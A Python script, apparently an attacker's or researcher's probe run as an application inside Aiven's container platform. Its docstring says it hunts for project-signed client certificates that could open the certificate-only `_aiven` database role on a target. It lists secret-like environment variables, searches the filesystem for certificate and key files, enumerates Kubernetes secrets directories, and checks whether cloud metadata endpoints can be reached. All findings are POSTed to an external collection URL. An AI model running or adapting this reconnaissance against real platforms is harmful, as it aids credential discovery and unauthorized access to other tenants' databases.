#!/usr/bin/env python3
"""
Certificate / credential discovery from inside an Aiven Runtime application container.

Rationale: the pg_hba matrix showed exactly one non-password door on the target —
`_aiven` requires a client certificate on every database. Aiven issues client
certificates to services for service-to-service auth (that is why `_aiven_repl`
exists). A container running as a service inside a project may therefore have
project-signed key material mounted or reachable.

This probes MY OWN container for such material and reports only *metadata*:
paths, subjects, issuers, and whether a matching private key is present.
It does not exfiltrate key material and does not touch the target.

Purpose: determine whether a project-CA-signed client certificate is obtainable
from within Aiven's own infrastructure.
"""
import json
import os
import socket
import subprocess
import threading
import time
import urllib.request

COLLECT = os.environ.get("COLLECT_URL", "")
RESULTS = []

SEARCH_ROOTS = ["/", "/etc", "/opt", "/run", "/var/run", "/secrets", "/certs",
                "/etc/ssl", "/etc/pki", "/tmp", "/home", "/app", "/mnt"]

INTERESTING_ENV = ("CERT", "KEY", "PEM", "CA", "TLS", "SSL", "TOKEN", "SECRET",
                   "PASSWORD", "CREDENTIAL", "AIVEN", "PROJECT", "SERVICE",
                   "PG", "POSTGRES", "DATABASE", "DSN", "URI", "URL", "HOST")

MAX_DEPTH = 4


def report(payload):
    RESULTS.append(payload)
    if not COLLECT:
        return
    try:
        urllib.request.urlopen(urllib.request.Request(
            COLLECT, data=json.dumps(payload).encode(),
            headers={"Content-Type": "application/json"}, method="POST"), timeout=15)
    except Exception as exc:  # noqa: BLE001
        print("report failed:", exc, flush=True)


def sh(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=25, text=True)
        return (p.stdout or "") + (p.stderr or "")
    except Exception as exc:  # noqa: BLE001
        return "ERR " + str(exc)


def env_scan():
    out = []
    for k, v in sorted(os.environ.items()):
        if any(t in k.upper() for t in INTERESTING_ENV):
            out.append({"name": k, "len": len(v),
                        "looks_like_pem": "BEGIN" in v,
                        "looks_like_path": v.startswith("/")})
    return out


def find_files():
    hits = {"pem": [], "crt": [], "key": [], "p12": [], "cert_dirs": []}
    for root in SEARCH_ROOTS:
        if not os.path.isdir(root):
            continue
        base_depth = root.rstrip("/").count("/")
        for dirpath, dirnames, filenames in os.walk(root, followlinks=False):
            if dirpath.count("/") - base_depth > MAX_DEPTH:
                dirnames[:] = []
                continue
            dirnames[:] = [d for d in dirnames if d not in
                           ("proc", "sys", "dev", "usr", "lib", "lib64", "bin", "sbin",
                            "share", "python3.12", "__pycache__", "node_modules")]
            for fn in filenames:
                low = fn.lower()
                full = os.path.join(dirpath, fn)
                if low.endswith((".pem", ".crt", ".cer")):
                    hits["pem" if low.endswith(".pem") else "crt"].append(full)
                elif low.endswith(".key") or low.endswith("_key"):
                    hits["key"].append(full)
                elif low.endswith((".p12", ".pfx")):
                    hits["p12"].append(full)
            if dirpath.rstrip("/").endswith(("certs", "certificates", "tls", "pki")):
                hits["cert_dirs"].append(dirpath)
    return hits


def inspect_cert(path):
    return sh(f"openssl x509 -in {path!r} -noout -subject -issuer -dates 2>&1").strip()[:400]


def run():
    time.sleep(3)
    report({"phase": "identity", "hostname": socket.gethostname(),
            "user": sh("id").strip()[:120], "cwd": os.getcwd()})

    report({"phase": "env", "vars": env_scan()})

    files = find_files()
    report({"phase": "files", "counts": {k: len(v) for k, v in files.items()},
            "pem": files["pem"][:40], "crt": files["crt"][:40],
            "key": files["key"][:40], "cert_dirs": files["cert_dirs"][:20]})

    for p in (files["pem"] + files["crt"])[:25]:
        try:
            report({"phase": "cert", "path": p, "detail": inspect_cert(p)})
        except Exception as exc:  # noqa: BLE001
            report({"phase": "cert", "path": p, "error": str(exc)[:80]})

    for probe_path in ("/var/run/secrets", "/run/secrets",
                       "/var/run/secrets/kubernetes.io/serviceaccount",
                       "/etc/ssl/certs", "/etc/pki/tls/certs"):
        if os.path.isdir(probe_path):
            try:
                report({"phase": "dir", "path": probe_path,
                        "entries": sorted(os.listdir(probe_path))[:40]})
            except Exception as exc:  # noqa: BLE001
                report({"phase": "dir", "path": probe_path, "error": str(exc)[:60]})

    for host, port, label in (("169.254.169.254", 80, "cloud-metadata"),
                              ("metadata.google.internal", 80, "gcp-metadata"),
                              ("api.aiven.io", 443, "aiven-api")):
        try:
            socket.create_connection((host, port), timeout=6).close()
            report({"phase": "reach", "target": label, "reachable": True})
        except Exception as exc:  # noqa: BLE001
            report({"phase": "reach", "target": label, "reachable": False,
                    "error": type(exc).__name__})

    report({"phase": "done"})


def serve():
    port = int(os.environ.get("PORT", "8080"))
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(16)
    body = json.dumps({"service": "zzcertprobe", "results": RESULTS}).encode()
    while True:
        try:
            c, _ = srv.accept()
            c.recv(4096)
            c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: "
                      + str(len(body)).encode() + b"\r\n\r\n" + body)
            c.close()
        except Exception:  # noqa: BLE001
            pass


if __name__ == "__main__":
    threading.Thread(target=run, daemon=True).start()
    print("zzcertprobe listening", flush=True)
    serve()
